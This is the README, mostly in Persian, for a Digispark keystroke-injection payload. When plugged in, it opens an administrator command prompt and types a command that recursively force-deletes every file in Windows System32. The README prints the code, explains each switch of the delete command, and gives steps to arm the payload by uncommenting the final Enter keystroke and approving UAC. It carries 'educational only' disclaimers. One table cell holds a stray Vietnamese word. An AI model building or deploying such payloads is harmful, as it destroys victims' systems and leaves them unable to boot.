# DeleteSystem32.ino

> ⛔ **DESTRUCTIVE — EDUCATIONAL USE ONLY. TEST ON A VM.**
> Types a System32 delete command inside an **admin CMD** window.
> Windows will not boot if the command is executed.

پی‌لود دیجی‌اسپارک که دستور پاک‌سازی `System32` را داخل یک پنجره‌ی **cmd با دسترسی ادمین** تایپ می‌کند.

---

## 🎯 کاری که انجام می‌دهد

1. `Win + R` → باز شدن Run
2. تایپ `cmd` با `DigiKeyboard.print()`
3. `Ctrl + Shift + Enter` → cmd با دسترسی ادمین
4. UAC → ⚠️ باید دستی تأیید شود
5. تایپ دستور: `del /f /s /q /a C:\Windows\System32\*.*`
6. ⛔ **Enter کامنت شده** — برای اجرای واقعی باید uncomment شود

---

## 🛡️ وضعیت اجرا (SAFE MODE)

این نسخه در حالت **ایمن** کامیت شده — دستور تایپ می‌شود ولی **اجرا نمی‌شود** چون Enter آخر کامنت است:

```cpp
DigiKeyboard.print("del /f /s /q /a C:\\Windows\\System32\\*.*");
DigiKeyboard.delay(500);

// ⛔ TO EXECUTE: uncomment the line below (this Enter runs the command!)
// DigiKeyboard.sendKeyStroke(KEY_ENTER);
```

### برای فعال‌سازی واقعی

کامنت `//` بالای `sendKeyStroke(KEY_ENTER)` را بردار و دوباره فلش کن.
همچنین باید روی پنجره‌ی **UAC** هم Yes بزنی.

---

## 🌍 محدودیت زبان

از `DigiKeyboard.print()` استفاده می‌کند → **فقط با کیبورد English (US)** کار می‌کند.
برای همه‌ی زبان‌ها از `DeleteSystem32_AnyLanguage` استفاده کن.

---

## 📖 توضیح دستور

```
del /f /s /q /a C:\Windows\System32\*.*
```

| سوئیچ | کار |
|-------|------|
| `/f` | حذف فایل‌های read-only |
| `/s` | حذف در همه‌ی زیرپوشه‌ها |
| `/q` | بدون hỏi |
| `/a` | همه‌ی اتریبیوت‌ها (hidden/system هم) |
| `*.*` | همه‌ی فایل‌ها |

---

## 📚 فایل‌های مرتبط

- `DeleteSystem32_AnyLanguage/` — نسخه‌ی مستقل از زبان کیبورد
- `AdminCmd_AnyLanguage/` — نسخه‌ی غیرمخرب برای cmd ادمین (برای تست امن)
- `DIGIKEYBOARD_GUIDE.md` — راهنمای کامل DigiKeyboard

---

**فقط برای آموزش — استفاده‌ی غیرمجاز غیرقانونی است**
